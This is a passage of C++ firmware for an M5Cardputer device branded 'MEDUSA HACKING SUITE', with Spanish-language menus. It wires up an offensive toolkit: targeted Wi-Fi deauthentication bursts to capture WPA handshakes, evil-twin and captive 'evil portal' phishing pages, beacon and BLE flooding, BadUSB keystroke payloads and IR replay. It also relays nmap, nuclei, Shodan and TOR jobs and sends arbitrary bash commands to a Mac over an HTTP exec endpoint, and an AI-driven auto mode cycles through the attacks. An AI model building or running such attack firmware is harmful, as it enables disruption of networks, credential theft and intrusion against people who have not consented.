    if (targetedHsMode) { drawTargetedHandshakeScreen(); return; }
    if (st == ST_MODE_3_MEDUSA) { drawMedusaDashboard(); return; }
    if (st == ST_RESPONSE) { drawWrappedResponse(lastResponse); return; }
    if (st == ST_WIFI_SCAN) { drawList("[ SELECCIONA RED WI-FI ]", scannedWifiLabels, wifiListIndex, "Enter=Conectar `=Menu"); return; }
    if (st == ST_HS_TARGET_SCAN) { drawList("[ TARGET HANDSHAKE + DEAUTH ]", hsTargetLabels, hsTargetIndex, "Enter=Atacar `=Menu"); return; }
    if (st == ST_PORTAL_HTML_LIST) { drawList("[ MASCARA .HTML DESDE SD ]", portalHtmlFiles, portalHtmlIndex, "Enter=Lanzar Portal `=Menu"); return; }
    if (st == ST_IR_LIST) { drawList("[ REPLAY IR DESDE SD ]", irSavedLabels, irListIndex, "Enter=Emitir IR `=Menu"); return; }
    if (st == ST_INPUT) {
        M5Cardputer.Display.fillScreen(C_BG); drawStatusbar();
        M5Cardputer.Display.setTextColor(C_ACCENT, C_BG);
        M5Cardputer.Display.setCursor(4, 30);
        M5Cardputer.Display.print(trunc(inputPrompt, maxCharsForWidth()));
        drawInputBar("Input> "); return;
    }
    if (st == ST_MAIN_MENU) drawList("[ MEDUSA HACKING SUITE v4.0 ]", mainModes, mainIndex);
    else {
        String title = (activeModeContext == 0) ? "[ 1. ENLACE ASISTENTE & IA ]" :
                       (activeModeContext == 11) ? "[ VOZ, MIC & AUDIO IA ]" :
                       (activeModeContext == 10) ? "[ COMANDOS RAPIDOS ia_cli ]" :
                       (activeModeContext == 12) ? "[ OSINT & ATAQUES REMOTO MAC ]" :
                       (activeModeContext == 1) ? "[ 2. MEDUSA TACTICAL OPS ]" :
                       (activeModeContext == 3) ? "[ 4. MODO ESCLAVO RPC ]" : "[ 5. AJUSTES COREOS ]";
        drawList(title, currentSubMenu, subIndex);
    }
}

void executeSubAction(int idx) {
    if (activeModeContext == 0) {
        liveChatSession = false;
        if (idx == 0) {
            activeModeContext = 11;
            currentSubMenu = {"1. Walkie-Talkie IA (6s)", "2. Dictado Largo IA (15s)", "3. Voz -> Solo Texto (8s)", "4. Escribir -> Bocina (TTS)", "5. Repetir Ultimo Audio MP3"};
            subIndex = 0; drawUI();
        }
        else if (idx == 1) {
            liveChatSession = true;
            inputActionType = 1; inputPrompt = "Chat Vivo ia_cli:"; inputBuffer = ""; st = ST_INPUT; drawUI();
        }
        else if (idx == 2) fetchCliLogs();
        else if (idx == 3) {
            activeModeContext = 10;
            currentSubMenu = {"1. /status (Estado 9Router)", "2. /models (Modelos Activos)", "3. /clear (Limpiar Memoria)", "4. /audit (Auditoria Red)", "5. /arsenal (Herramientas)", "6. /manual (Guia Comandos)"};
            subIndex = 0; drawUI();
        }
        else if (idx == 4) {
            activeModeContext = 12;
            currentSubMenu = {"1. Sherlock OSINT Usuario", "2. Shodan / InternetDB IP", "3. Nmap Scan (-sV -T4)", "4. Kill Chain (Subfinder+Nuclei)", "5. Activar Sigilo TOR", "6. Desactivar Sigilo TOR", "7. Ver IP Publica Actual", "8. Listar Diccionarios Wi-Fi", "9. Ejecutar Comando Bash Mac"};
            subIndex = 0; drawUI();
        }
        else if (idx == 5) fetchBridgeInfo();
    } else if (activeModeContext == 12) {
        if (idx == 0) { inputActionType = 10; inputPrompt = "Sherlock Usuario:"; inputBuffer = ""; st = ST_INPUT; drawUI(); }
        else if (idx == 1) { inputActionType = 11; inputPrompt = "Shodan IPv4:"; inputBuffer = "8.8.8.8"; st = ST_INPUT; drawUI(); }
        else if (idx == 2) { inputActionType = 12; inputPrompt = "Nmap Target IP/Host:"; inputBuffer = serverIP; st = ST_INPUT; drawUI(); }
        else if (idx == 3) { inputActionType = 13; inputPrompt = "KillChain Dominio:"; inputBuffer = ""; st = ST_INPUT; drawUI(); }
        else if (idx == 4) sendCommandToAssistant("12 on", false);
        else if (idx == 5) sendCommandToAssistant("12 off", false);
        else if (idx == 6) sendCommandToAssistant("12 ip", false);
        else if (idx == 7) sendCommandToAssistant("5", false);
        else if (idx == 8) { inputActionType = 14; inputPrompt = "Comando Bash en Mac:"; inputBuffer = ""; st = ST_INPUT; drawUI(); }
    } else if (activeModeContext == 11) {
        if (idx == 0) captureAndSendVoice(6, false);
        else if (idx == 1) captureAndSendVoice(15, false);
        else if (idx == 2) captureAndSendVoice(8, true);
        else if (idx == 3) { inputActionType = 5; inputPrompt = "Texto para hablar en bocina:"; inputBuffer = ""; st = ST_INPUT; drawUI(); }
        else if (idx == 4) {
            setOut("Reproduciendo ultimo MP3...");
            if (!downloadAndPlayMp3("http://" + serverIP + ":" + String(serverPort) + "/speaker/last.mp3")) {
                setOut("No hay audio MP3 previo en servidor.");
            }
        }
    } else if (activeModeContext == 10) {
        if (idx == 0) sendCommandToAssistant("/status", false);
        else if (idx == 1) sendCommandToAssistant("/models", false);
        else if (idx == 2) sendCommandToAssistant("/clear", false);
        else if (idx == 3) sendCommandToAssistant("/audit", false);
        else if (idx == 4) sendCommandToAssistant("/arsenal", false);
        else if (idx == 5) sendCommandToAssistant("/manual", false);
    } else if (activeModeContext == 1) {
        if (idx == 0) scanTargetsForHandshake();
        else if (idx == 1) setOut(smartEvilTwinAuto());
        else if (idx == 2) { inputActionType = 4; inputPrompt = "Nombre SSID Evil Portal:"; inputBuffer = "Free_WiFi_5G"; st = ST_INPUT; drawUI(); }
        else if (idx == 3) setOut(osintWifiFootprint());
        else if (idx == 4) setOut(osintBleFootprint(6));
        else if (idx == 5) setOut(toggleBeaconFlood());
        else if (idx == 6) setOut(toggleBleFlood());
        else if (idx == 7) { inputActionType = 3; inputPrompt = "Comando BadUSB HID:"; inputBuffer = "terminal"; st = ST_INPUT; drawUI(); }
        else if (idx == 8) setOut(nativeIrCapture());
        else if (idx == 9) setOut(nativeIrTransmit());
        else if (idx == 10) loadSavedIrCodesFromSD();
        else if (idx == 11) { inputActionType = 2; inputPrompt = "IP Objetivo TCP Scan:"; inputBuffer = serverIP; st = ST_INPUT; drawUI(); }
    } else if (activeModeContext == 3) {
        if (idx == 0) startSlaveServer(false);
        else if (idx == 1) startSlaveServer(true);
        else if (idx == 2) { slaveModeActive = !slaveModeActive; setOut(slaveModeActive ? "Modo Esclavo RPC ACTIVO" : "Modo Esclavo INACTIVO"); }
        else if (idx == 3) setOut("RPC Endpoints:\nWi-Fi: cardputer.local:5001/rpc\nUSB: 115200 baud JSON\nTools: handshake, evilportal, ir, raw_tx, sd");
    } else if (activeModeContext == 4) {
        if (idx == 0) scanWifiNetworksForConnect();
        else if (idx == 1) { applyTheme(themeIndex + 1, true); setOut("Tema cambiado:\n" + String(themeIndex == 0 ? "Matrix Verde" : (themeIndex == 1 ? "Cyberpunk Ambar" : "Monocromo"))); }
        else if (idx == 2) {
            int cur = getCpuFrequencyMhz();
            int next = (cur == 240) ? 160 : ((cur == 160) ? 80 : 240);
            setCpuFrequencyMhz(next);
            setOut("Frecuencia CPU ajustada:\n" + String(next) + " MHz");
        }
        else if (idx == 3) {
            screenBrightness = (screenBrightness >= 240) ? 80 : (screenBrightness + 80);
            M5Cardputer.Display.setBrightness(screenBrightness);
            setOut("Brillo pantalla: " + String(screenBrightness));
        }
        else if (idx == 4) { applyRotation(gRotation + 1, true); if (gW < gH) applyRotation(gRotation + 1, true); setOut("Rotacion guardada: " + String(gRotation)); }
        else if (idx == 5) {
            setOut("CoreOS Memoria & Estado:\nCPU: " + String(getCpuFrequencyMhz()) + " MHz\nSRAM Libre: " + String(ESP.getFreeHeap()/1024) + " KB\nPSRAM Libre: " + String(ESP.getFreePsram()/1024) + " KB\nEAPOL SD: " + String(eapolCapturedCount));
        }
        else if (idx == 6) { M5Cardputer.Display.fillScreen(C_BG); M5Cardputer.Display.setCursor(10, 50); M5Cardputer.Display.setTextColor(C_BRIGHT, C_BG); M5Cardputer.Display.print("Reiniciando CoreOS..."); delay(400); ESP.restart(); }
        else if (idx == 7) { inputActionType = 6; inputPrompt = "IP Mac (actual: " + serverIP + "):"; inputBuffer = serverIP; st = ST_INPUT; drawUI(); }
    }
}

// --- SETUP & LOOP ---
void setup() {
    Serial.begin(115200); delay(200);
    auto cfg = M5.config(); M5Cardputer.begin(cfg, true);
    prefs.begin("ia_bridge", false);
    applyTheme(prefs.getInt("theme", 0), false);
    autoOrient();
    drawMedusaBootSplash();
    M5Cardputer.Display.setBrightness(screenBrightness);
    M5Cardputer.Display.fillScreen(C_BG);
    screenBrightness = prefs.getInt("bright", screenBrightness);
    speakerVolume = prefs.getInt("vol", 160);
    M5Cardputer.Display.setBrightness(screenBrightness);
    M5Cardputer.Speaker.begin(); M5Cardputer.Speaker.setVolume(speakerVolume);
    setRgbLed(0, 0, 0);

    SPI.begin(SD_SPI_SCK_PIN, SD_SPI_MISO_PIN, SD_SPI_MOSI_PIN, SD_SPI_CS_PIN);
    if (SD.begin(SD_SPI_CS_PIN, SPI, 25000000)) {
        sdMounted = true;
        ensureDefaultPortalTemplates();
    }
    
    savedSSID = prefs.getString("ssid", ""); savedPass = prefs.getString("pass", "");
    serverIP = prefs.getString("server_ip", "192.168.1.100");
    WiFi.mode(WIFI_STA); delay(50);
    if (savedSSID.length()) {
        WiFi.begin(savedSSID.c_str(), savedPass.c_str());
        unsigned long t = millis();
        while (WiFi.status() != WL_CONNECTED && millis() - t < 5000) delay(200);
    }
    wifiConnected = (WiFi.status() == WL_CONNECTED);
    if (wifiConnected) { MDNS.begin("cardputer"); MDNS.addService("http", "tcp", 5001); }
    
    slaveServer.on("/rpc", HTTP_POST, handleSlaveRpc); slaveServer.begin();
    hwSetup(); 
    setupEndpoints(); 
    lastUserActivityMs = millis();
    st = ST_MAIN_MENU; 
    drawUI();
}

void loop() {
    M5Cardputer.update();
    handleSerialMaster();
    updateAgentLedAndMood();

    if (medusaAutoMode && (millis() - lastPorkchopAiSyncMs > 12000)) {
        runMedusaAiCycle();
    }

    if (!screenAsleep && !isProcessing && (millis() - lastUserActivityMs > 30000)) {
        M5Cardputer.Display.setBrightness(0);
        screenAsleep = true;
    }

    if (wifiConnected || evilPortalActive) server.handleClient();
    if (evilPortalActive) dnsServer.processNextRequest();
    if (slaveModeActive && wifiConnected) slaveServer.handleClient();
    bridgeTick();

    if (!medusaAutoMode && !targetedHsMode && !evilPortalActive && !beaconFloodActive) {
        wifiConnected = (WiFi.status() == WL_CONNECTED);
    }

    if (targetedHsMode) {
        if (millis() - lastDeauthBurst > 900) {
            lastDeauthBurst = millis();
            esp_wifi_set_channel(targetHsChannel, WIFI_SECOND_CHAN_NONE);
            sendTargetedDeauthFrame(targetBssid);
            drawTargetedHandshakeScreen();
        }
    }

    if (medusaAutoMode) {
        if (millis() - lastChannelHop > dynamicDwellMs) {
            lastChannelHop = millis();
            channelActivityScore[medusaChannel] = 0;
            medusaChannel = (medusaChannel % 13) + 1;
            esp_wifi_set_channel(medusaChannel, WIFI_SECOND_CHAN_NONE);
            uint32_t nextScore = channelActivityScore[medusaChannel];
            dynamicDwellMs = (nextScore > 10) ? 1400 : 350;
            if (st == ST_MODE_3_MEDUSA) drawMedusaDashboard();
        }
    }

    if (beaconFloodActive) {
        if (millis() - lastBeaconTick > 50) {
            lastBeaconTick = millis();
            medusaChannel = (medusaChannel % 11) + 1;
            esp_wifi_set_channel(medusaChannel, WIFI_SECOND_CHAN_NONE);
            sendRandomBeacon();
        }
    }
    
    if (M5Cardputer.Keyboard.isChange() && M5Cardputer.Keyboard.isPressed()) {
        lastUserActivityMs = millis();
        if (screenAsleep) {
            screenAsleep = false;
            M5Cardputer.Display.setBrightness(screenBrightness);
            return;
        }
        auto status = M5Cardputer.Keyboard.keysState();
        for (auto c : status.word) {
            if (c == '`') {
                if (medusaAutoMode) stopMedusaEngine();
                if (targetedHsMode) {
                    uint32_t cap = targetEapolCount;
                    stopTargetedHandshakeCapture();
                    setOut("[+] Captura Handshake finalizada!\nTarget: " + targetHsSsid + "\nTramas EAPOL: " + String(cap) + "\nGuardado en /captures/");
                    return;
                }
                st = ST_MAIN_MENU; drawUI(); return;
            }
            if (st == ST_RESPONSE && lastResponse.startsWith("[MEDUSA AGENT + STATION]")) {
                if (c == '1') { scanTargetsForHandshake(); return; }
                if (c == '2') { sendCommandToAssistant("3 " + serverIP, false); return; }
                if (c == '3') { startMedusaEngine(); lastPorkchopAiSyncMs = millis(); st = ST_MODE_3_MEDUSA; drawMedusaDashboard(); return; }
            }
            if ((c == 'c' || c == 'C') && st == ST_MODE_3_MEDUSA) {
                liveChatSession = true;
                inputActionType = 1;
                inputPrompt = "Medusa Chat IA:";
                inputBuffer = "";
                st = ST_INPUT;
                drawUI();
                return;
            }
            if ((c == 'r' || c == 'R') && st != ST_INPUT) { applyRotation(gRotation + 1, true); if (gW < gH) applyRotation(gRotation + 1, true); drawUI(); return; }
        }
        if (status.enter) {
            if (targetedHsMode) {
                uint32_t cap = targetEapolCount;
                stopTargetedHandshakeCapture();
                setOut("[+] Captura Handshake finalizada!\nTarget: " + targetHsSsid + "\nTramas EAPOL: " + String(cap) + "\nGuardado en /captures/");
                return;
            }
            if (st == ST_MAIN_MENU) {
                if (mainIndex == 0) { activeModeContext = 0; currentSubMenu = {"1. [VOZ & AUDIO] Mic, TTS & Voz", "2. [CHAT LIVE] Chat Interactivo Texto", "3. [LIVE] Ver Ultimo Texto ia_cli", "4. [CMD] Comandos Rapidos ia_cli", "5. [OSINT MAC] Ataques & Tools Mac", "6. Info Sistema & Bridge"}; subIndex = 0; st = ST_MODE_1_ASISTENTE; drawUI(); }
                else if (mainIndex == 1) { activeModeContext = 1; currentSubMenu = {"1. Handshake Target (Scan+Deauth)", "2. Auto Evil-Twin Clonador IA", "3. Evil Portal (SSID + .html SD)", "4. OSINT Wi-Fi Footprint (CSV)", "5. OSINT BLE Asset Scan (CSV)", "6. Wi-Fi Beacon Flood (802.11)", "7. BLE Proximity Flood", "8. BadUSB HID Payload", "9. Capturar IR (Grove G1)", "10. Emitir Ultimo IR (G44)", "11. Replay IR desde SD (txt)", "12. Scan Puertos TCP Objetivo"}; subIndex = 0; st = ST_MODE_2_HACKING; drawUI(); }
                else if (mainIndex == 2) { st = ST_MODE_3_MEDUSA; drawUI(); }
                else if (mainIndex == 3) { activeModeContext = 3; currentSubMenu = {"1. Servidor RPC (Red Local)", "2. Crear Red AP Esclavo", "3. Alternar Estado Esclavo", "4. Info Endpoints RPC"}; subIndex = 0; st = ST_MODE_4_ESCLAVO; drawUI(); }
                else if (mainIndex == 4) { activeModeContext = 4; currentSubMenu = {"1. Buscar y Conectar Wi-Fi", "2. Cambiar Tema (Matrix/Ambar)", "3. Frecuencia CPU (80/160/240)", "4. Brillo Pantalla LCD", "5. Rotar Pantalla Landscape", "6. CoreOS SRAM/PSRAM & Stats", "7. Reinicio Rapido"}; subIndex = 0; st = ST_MODE_5_AJUSTES; drawUI(); }
            } else if (st == ST_MODE_3_MEDUSA) {
                if (medusaAutoMode) stopMedusaEngine();
                else { startMedusaEngine(); lastPorkchopAiSyncMs = millis(); }
                drawMedusaDashboard();
            } else if (st == ST_HS_TARGET_SCAN && !hsTargets.empty()) {
                startTargetedHandshakeCapture(hsTargets[hsTargetIndex]);
                drawTargetedHandshakeScreen();
            } else if (st == ST_PORTAL_HTML_LIST && !portalHtmlFiles.empty()) {
                setOut(startEvilPortalFromSdTemplate(pendingPortalSsid, portalHtmlFiles[portalHtmlIndex]));
            } else if (st == ST_WIFI_SCAN && !scannedSSIDs.empty() && scannedSSIDs[wifiListIndex].length()) {
                targetConnectSSID = scannedSSIDs[wifiListIndex]; inputActionType = 0; inputBuffer = ""; inputPrompt = "Clave para " + targetConnectSSID + ":"; st = ST_INPUT; drawUI();
            } else if (st == ST_IR_LIST && !irSavedRawLines.empty()) {
                emitSelectedIrFromList(irListIndex);
            } else if (st >= ST_MODE_1_ASISTENTE && st <= ST_MODE_5_AJUSTES) executeSubAction(subIndex);
            else if (st == ST_RESPONSE) { if (liveChatSession) { inputActionType = 1; inputPrompt = "Responder a ia_cli:"; inputBuffer = ""; st = ST_INPUT; drawUI(); } else { st = ST_MAIN_MENU; drawUI(); } }
            else if (st == ST_INPUT) {
                String val = inputBuffer; inputBuffer = "";
                if (inputActionType == 0) {
                    savedSSID = targetConnectSSID; savedPass = val;
                    prefs.putString("ssid", savedSSID); prefs.putString("pass", savedPass);
                    M5Cardputer.Display.fillScreen(C_BG); drawStatusbar();
                    M5Cardputer.Display.setTextColor(C_BRIGHT, C_BG);
                    M5Cardputer.Display.setCursor(4, 45);
                    M5Cardputer.Display.print("Conectando a " + savedSSID + "...");
                    WiFi.mode(WIFI_STA); WiFi.begin(savedSSID.c_str(), savedPass.c_str());
                    unsigned long t = millis();
                    while (WiFi.status() != WL_CONNECTED && millis() - t < 8000) delay(250);
                    wifiConnected = (WiFi.status() == WL_CONNECTED);
                    if (wifiConnected) { MDNS.begin("cardputer"); MDNS.addService("http", "tcp", 5001); setOut("Conectado a " + savedSSID + "\nIP: " + WiFi.localIP().toString()); }
                    else setOut("Fallo al conectar con " + savedSSID);
                } else if (inputActionType == 1) sendCommandToAssistant(val, false);
                else if (inputActionType == 5) sendCommandToAssistant("/tts " + val, true);
                else if (inputActionType == 2) setOut(osintTcpPortScan(val));
                else if (inputActionType == 3) setOut(executeBadUsbPayload(val));
                else if (inputActionType == 4) openPortalHtmlSelector(val);
                else if (inputActionType == 6 && val.length() >= 7) { serverIP = val; prefs.putString("server_ip", serverIP); setOut("IP Servidor guardada:\n" + serverIP + ":" + String(serverPort)); }
                else if (inputActionType == 10 && val.length()) sendCommandToAssistant("1 " + val, false);
                else if (inputActionType == 11 && val.length()) sendCommandToAssistant("2 " + val, false);
                else if (inputActionType == 12 && val.length()) sendCommandToAssistant("3 " + val, false);
                else if (inputActionType == 13 && val.length()) sendCommandToAssistant("4 " + val, false);
                else if (inputActionType == 14 && val.length()) {
                    isProcessing = true; setRgbLed(50, 0, 0); setOut("Ejecutando en Mac:\n" + val);
                    WiFiClient client; HTTPClient http;
                    http.begin(client, "http://" + serverIP + ":" + String(serverPort) + "/remote/exec");
                    http.setTimeout(60000); http.addHeader("Content-Type", "application/json");
                    JsonDocument d; d["action_id"] = "sys_cmd"; d["target"] = val;
                    String pl; serializeJson(d, pl);
                    int c = http.POST(pl);
                    if (c > 0) {
                        JsonDocument r;
                        if (!deserializeJson(r, http.getString())) setOut(r["response"].as<String>());
                    } else setOut("Error HTTP: " + String(c));
                    http.end(); isProcessing = false; setRgbLed(0, 0, 0);
                }
            }
            return;
        }
        if (st != ST_INPUT) {
            for (auto c : status.word) {
                if (c == '-' || c == '=') {
                    speakerVolume = constrain(speakerVolume + (c == '=' ? 25 : -25), 0, 255);
                    M5Cardputer.Speaker.setVolume(speakerVolume);
                    prefs.putInt("vol", speakerVolume);
                    M5Cardputer.Speaker.tone(c == '=' ? 1100 : 750, 45);
                    M5Cardputer.Display.fillRect(0, 0, gW, 18, C_DARKBG);
                    M5Cardputer.Display.setTextColor(C_ACCENT, C_DARKBG);
                    M5Cardputer.Display.setCursor(4, 5);
                    M5Cardputer.Display.print("VOLUMEN BOCINA: " + String((speakerVolume * 100) / 255) + "%");
                    return;
                }
                if (c == '[' || c == ']') {
                    screenBrightness = constrain(screenBrightness + (c == ']' ? 30 : -30), 20, 255);
                    M5Cardputer.Display.setBrightness(screenBrightness);
                    prefs.putInt("bright", screenBrightness);
                    M5Cardputer.Display.fillRect(0, 0, gW, 18, C_DARKBG);
                    M5Cardputer.Display.setTextColor(C_ACCENT, C_DARKBG);
                    M5Cardputer.Display.setCursor(4, 5);
                    M5Cardputer.Display.print("BRILLO LCD: " + String((screenBrightness * 100) / 255) + "%");
                    return;
                }
                if (c == ';') {
                    if (st == ST_MAIN_MENU) mainIndex = (mainIndex - 1 + mainModes.size()) % mainModes.size();
                    else if (st == ST_WIFI_SCAN) wifiListIndex = (wifiListIndex - 1 + scannedWifiLabels.size()) % scannedWifiLabels.size();
                    else if (st == ST_HS_TARGET_SCAN) hsTargetIndex = (hsTargetIndex - 1 + hsTargetLabels.size()) % hsTargetLabels.size();
                    else if (st == ST_PORTAL_HTML_LIST) portalHtmlIndex = (portalHtmlIndex - 1 + portalHtmlFiles.size()) % portalHtmlFiles.size();
                    else if (st == ST_IR_LIST) irListIndex = (irListIndex - 1 + irSavedLabels.size()) % irSavedLabels.size();
                    else if (st >= ST_MODE_1_ASISTENTE && st <= ST_MODE_5_AJUSTES) subIndex = (subIndex - 1 + currentSubMenu.size()) % currentSubMenu.size();
                    else if (st == ST_RESPONSE && responseScrollLine > 0) responseScrollLine--;
                    drawUI(); return;
                }
                if (c == '.') {
                    if (st == ST_MAIN_MENU) mainIndex = (mainIndex + 1) % mainModes.size();
                    else if (st == ST_WIFI_SCAN) wifiListIndex = (wifiListIndex + 1) % scannedWifiLabels.size();
                    else if (st == ST_HS_TARGET_SCAN) hsTargetIndex = (hsTargetIndex + 1) % hsTargetLabels.size();
                    else if (st == ST_PORTAL_HTML_LIST) portalHtmlIndex = (portalHtmlIndex + 1) % portalHtmlFiles.size();
                    else if (st == ST_IR_LIST) irListIndex = (irListIndex + 1) % irSavedLabels.size();
                    else if (st >= ST_MODE_1_ASISTENTE && st <= ST_MODE_5_AJUSTES) subIndex = (subIndex + 1) % currentSubMenu.size();
                    else if (st == ST_RESPONSE) responseScrollLine++;
                    drawUI(); return;
                }
            }
        }
        if (st == ST_INPUT) {
            bool redraw = false;
            for (auto c : status.word) { if (c != '`') { inputBuffer += c; redraw = true; } }
            if (status.del && inputBuffer.length()) { inputBuffer.remove(inputBuffer.length() - 1); redraw = true; }
            if (redraw) drawUI();
        }
    }
}
